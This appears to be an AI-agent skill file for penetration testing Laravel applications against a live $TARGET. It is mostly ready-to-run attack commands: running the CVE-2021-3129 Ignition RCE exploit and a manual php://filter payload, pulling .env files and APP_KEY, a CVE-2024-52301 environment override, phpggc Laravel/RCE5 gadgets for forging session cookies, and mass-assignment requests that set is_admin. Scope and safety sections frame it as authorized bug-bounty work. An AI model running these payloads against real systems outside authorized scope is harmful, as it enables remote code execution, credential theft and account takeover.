---
name: hunt-laravel
description: >
  Use when recon identifies a PHP Laravel application (laravel_session cookie, Whoops/Ignition error pages, _ignition/health-check, /telescope, /horizon, or Laravel signed URLs) to audit APP_DEBUG / CVE-2021-3129 Ignition RCE, CVE-2024-52301 env override, Telescope/Horizon leaks, .env APP_KEY exposure, Eloquent mass assignment, and signed-URL tampering. Do not use for non-PHP/non-Laravel stacks.
---

# Laravel Framework Security Testing (Ignition, Telescope, Horizon & Signed URLs)

## Objective

Detect and verify Laravel-specific debug, diagnostic dashboard, environment-override, signed-URL, and Eloquent mass-assignment vulnerabilities.

## When To Use

- Target emits `laravel_session`, `Whoops`/`Ignition` debug traces, `/_ignition`, `/telescope`, `/horizon`, or `?signature=` URLs.
- **Do NOT use when** testing ASP.NET (`hunt-aspnet`), Node.js (`hunt-nodejs`), or Spring Boot (`hunt-springboot`).

## Workflow Steps

### HUNT-LARAVEL — Laravel Specific Vulnerabilities

## Crown Jewel Targets

Laravel debug mode enabled in production = instant RCE via Ignition (CVE-2021-3129).

**Highest-value findings:**
- **Ignition RCE (CVE-2021-3129)** — `APP_DEBUG=true` + Laravel < 8.4.2 → `/_ignition/execute-solution` RCE without auth
- **Telescope dashboard** — `/telescope` exposes full request/response logs, DB queries, Redis commands, scheduled jobs, environment variables
- **Horizon dashboard** — `/horizon` exposes queue job details, failed jobs with full payloads (may contain API keys, PII)
- **Signed URL manipulation** — if `URL::signedRoute` validates wrong params → bypass signed URL → unauthorized actions
- **.env exposure** — `APP_KEY` leaked → decrypt all encrypted cookies → forge session → ATO

---

## Phase 1 — Fingerprint Laravel

```bash
### Laravel-specific indicators
curl -sI https://$TARGET/ | grep -i "laravel_session\|x-powered-by.*php"
curl -s https://$TARGET/ | grep -i "laravel\|Illuminate\|csrf-token"

### Common Laravel paths
for path in /storage /public /resources "/vendor/laravel" "/.env" "/artisan"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$path")
  [ "$STATUS" != "404" ] && echo "$path: $STATUS"
done

### Check error page (trigger 404)
curl -s "https://$TARGET/definitely-does-not-exist-xyz" | grep -i "laravel\|Whoops\|Ignition\|symfony"
```

---

## Phase 2 — Debug Mode & Ignition RCE (CVE-2021-3129)

```bash
### Step 1: Check if debug mode is enabled (Whoops error page)
curl -s "https://$TARGET/nonexistent" | grep -i "Whoops\|APP_DEBUG\|Ignition"

### If Whoops/Ignition is visible → debug mode ON → test CVE-2021-3129

### Step 2: Check Ignition endpoint
curl -s "https://$TARGET/_ignition/health-check" | head -5

### Step 3: CVE-2021-3129 — Laravel < 8.4.2 RCE via log file manipulation
### (Requires debug mode + writable storage/logs)
### Tool: ambionics/laravel-ignition-rce
git clone https://github.com/ambionics/laravel-ignition-rce /tmp/laravel-rce
php /tmp/laravel-rce/exploit.php https://$TARGET "id"

### Manual test — send solution request
curl -s -X POST "https://$TARGET/_ignition/execute-solution" \
  -H "Content-Type: application/json" \
  -d '{
    "solution": "Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution",
    "parameters": {
      "variableName": "x",
      "viewFile": "php://filter/write=convert.base64-decode/resource=../storage/logs/laravel.log"
    }
  }'
```

---

## Phase 3 — Laravel Telescope & Horizon

```bash
### Telescope — request/response logs, DB queries, jobs, cache, events
curl -s "https://$TARGET/telescope" | grep -i "telescope\|laravel"
curl -s "https://$TARGET/telescope/api/requests" | python3 -m json.tool 2>/dev/null | head -50
curl -s "https://$TARGET/telescope/api/commands" | python3 -m json.tool 2>/dev/null | head -30
curl -s "https://$TARGET/telescope/api/redis" | python3 -m json.tool 2>/dev/null | head -30
curl -s "https://$TARGET/telescope/api/environment" | python3 -m json.tool 2>/dev/null | head -50

### Horizon — queue worker dashboard
curl -s "https://$TARGET/horizon" | grep -i "horizon\|laravel"
curl -s "https://$TARGET/horizon/api/stats" | python3 -m json.tool 2>/dev/null
curl -s "https://$TARGET/horizon/api/jobs/failed" | python3 -m json.tool 2>/dev/null | head -50
### Failed job payloads often contain full request data including auth tokens

### Common paths
for path in /telescope /telescope/requests /telescope/api /horizon /horizon/api/stats; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$path")
  [ "$STATUS" = "200" ] && echo "[+] ACCESSIBLE: $TARGET$path"
done
```

---

## Phase 4 — .env File & APP_KEY Exposure

```bash
### Direct .env access
curl -s "https://$TARGET/.env" | grep -i "APP_KEY\|DB_PASSWORD\|SECRET\|KEY"
curl -s "https://$TARGET/.env.production"
curl -s "https://$TARGET/.env.backup"
curl -s "https://$TARGET/.env.local"

### If APP_KEY found:
APP_KEY="base64:XXXXXXX"
echo "APP_KEY=$APP_KEY"
### → Can decrypt all Laravel encrypted cookies
### → Can forge session cookies → ATO for any user

### Also check
curl -s "https://$TARGET/storage/logs/laravel.log" | tail -100 | grep -i "exception\|error\|key\|password"
```

---

## Phase 4b — Environment override via query args (CVE-2024-52301)
When `register_argc_argv=On` (php.ini), Laravel parses the query-string as CLI args, so `?--env=` overrides `APP_ENV` over HTTP -> flip the app into `local`/`testing` config (debug on, seeded creds, weaker guards).
```bash
curl -s "https://$TARGET/?--env=local"          # force debug/local config
curl -s "https://$TARGET/login?--env=testing"    # swap to testing DB/config
### Confirm: debug/Whoops page or a different env banner. Fixed 11.31.0 / 10.48.23 / 9.52.17.
```

## Phase 5 — Signed URL Manipulation

```bash
### Laravel signed URLs contain signature param: ?signature=HASH
### Find signed URL endpoints
cat recon/$TARGET/urls.txt | grep "signature="

### Test: modify a non-signature parameter — should fail validation
SIGNED_URL="https://$TARGET/unsubscribe?user=123&email=test@test.com&signature=VALID_SIG"

### Modify user ID → should fail if properly signed
curl -s "${SIGNED_URL/user=123/user=999}"

### Test signature bypass: remove signature entirely
curl -s "${SIGNED_URL/&signature=VALID_SIG/}"

### Test: does the app validate ALL parameters or just some?
curl -s "${SIGNED_URL}&extra=malicious"
```

---

## Phase 6 — Mass Assignment via Eloquent

```bash
### Laravel Eloquent ORM — if model uses $guarded=[] or $fillable=[] improperly
### Test: add extra fields to update/create requests

### Profile update
curl -s -X POST "https://$TARGET/api/profile" \
  -H "Cookie: laravel_session=SESSION" \
  -H "Content-Type: application/json" \
  -d '{"name": "Test", "email": "test@test.com", "is_admin": true, "role": "admin"}'

### Registration
curl -s -X POST "https://$TARGET/api/register" \
  -H "Content-Type: application/json" \
  -d '{"name": "Test", "email": "test@new.com", "password": "test123", "verified": true, "admin": 1}'
```

---

## Phase 7 — Laravel Cookie Deserialization

```bash
### If APP_KEY is known, forge a session cookie with malicious serialized payload
### Uses phpggc gadget chains

### Get the app key
APP_KEY=$(curl -s "https://$TARGET/.env" | grep "^APP_KEY=" | cut -d= -f2)

### Generate payload with phpggc
php phpggc Laravel/RCE5 system 'id' | base64

### Sign the cookie with the app key using laravel-cookie-forge script
### python3 laravel_cookie_forge.py --key "$APP_KEY" --payload "PHPGGC_PAYLOAD"
```

---

## Chain Table

| Laravel finding | Chain to | Impact |
|----------------|----------|--------|
| Debug mode ON | CVE-2021-3129 Ignition RCE | Critical RCE |
| Telescope accessible | Read API keys, DB queries, env vars | High - credential theft |
| Horizon accessible | Read failed job payloads | High - PII/token exfil |
| .env exposed with APP_KEY | Forge session cookie → ATO | Critical ATO |
| Signed URL bypass | Unauthorized actions (unsubscribe any user, etc.) | Medium-High |
| Mass assignment | Set is_admin=true → privilege escalation | Critical |

---

## Validation

✅ Ignition RCE: `id` command output returned in response
✅ Telescope: API responses contain DB queries with credentials or user tokens
✅ APP_KEY: Forged session cookie accepted, returns another user's profile
✅ Mass assignment: `is_admin: true` accepted, account now has admin privileges

**Severity:**
- Ignition RCE: Critical
- Telescope/Horizon with sensitive data: High
- .env with APP_KEY: Critical
- Mass assignment to admin: Critical

<!-- VULNIX-ADDED: Laravel Livewire component property tampering & Sanctum/Passport token scope checks -->
### Livewire Snapshot Tampering & `APP_KEY` Non-Destructive Validation
- **Livewire (`/livewire/update` / `/livewire/message/*`)**: Inspect `checksum` and `updates` payloads for unprotected public model properties (e.g., `user_id`, `role`, `price`) that mutate server state without authorization checks.
- **Safe `CVE-2021-3129` Pre-Check**: Verify `APP_DEBUG=true` AND `/_ignition/health-check` (`can_execute_commands: true`) before attempting any log-filter write, and confirm `laravel.log` read-only accessibility separately.

## Verification (System One)

<!-- VULNIX-ADDED: System One verification gate for hunt-laravel -->
- **Concrete Execution or Sensitive Data Proof**:
  1. **Debug / `CVE-2021-3129` / `CVE-2024-52301`**: Prove either explicit `APP_DEBUG` secret/env disclosure in the Whoops/Ignition response (beyond a generic 404) or safe read-only command output (`id`) under authorized scope.
  2. **Telescope / Horizon**: Show actual non-public DB queries, tokens, or failed-job PII returned by `/telescope/api/*` or `/horizon/api/*`, diffed against a 404 control.
  3. **Signed URL / Mass Assignment**: Demonstrate the unauthorized state change (e.g., `is_admin` persisted on `/api/profile`) in a follow-up GET.
- No finding from this skill is reported as confirmed until it also passes the triage-validation 7-Question Gate.

<!-- VULNIX-ADDED: Authorized scope and class-specific safety boundaries -->
## Boundaries

- Follow `scope.md` strictly. Never corrupt production `storage/logs/laravel.log` or write persistent PHP webshells during `CVE-2021-3129` testing; use test accounts for Eloquent mass-assignment checks.

<!-- VULNIX-ADDED: sub-agent mapping -->
## Sub-Agent Mapping
- **recon-agent:** Fingerprints Laravel apps (`laravel_session`, Whoops/Ignition debug traces, `/_ignition`, `/telescope`, `/horizon`, `?signature=` URLs).
- **test-agent:** Tests `APP_DEBUG`/Ignition `CVE-2021-3129`, `CVE-2024-52301` `?--env=`, Telescope/Horizon API leaks, `.env` `APP_KEY` exposure, signed-URL tampering, and Eloquent mass assignment.
- **verification-agent:** Runs this skill's `## Verification (System One)` section, then the `triage-validation` 7-Question Gate, before any finding is confirmed.
- **report-agent:** Not applicable — findings flow to `report-writing` (or `redteam-report-template` / `bugcrowd-reporting`) after `verification-agent` confirms them.

<!-- VULNIX-ADDED: example output -->
## Example Output

- **Type**: Unauthenticated Laravel Telescope Exposure Disclosing Session Tokens & DB Credentials
- **Endpoint/Target**: `https://app.client.example/telescope/api/requests`
- **Evidence**: Control `/nonexistent_881` returned `404`. `GET /telescope/api/requests` returned `200 OK` JSON containing live `Authorization: Bearer` headers and `DB_PASSWORD` in `/telescope/api/environment`.
- **Severity**: High (CVSS 8.6) — Unauthenticated diagnostic log and credential disclosure.
- **Reproduction Steps**:
  1. Request `/telescope/api/requests` and `/telescope/api/environment`.
  2. Confirm live session headers and environment secrets in JSON response.
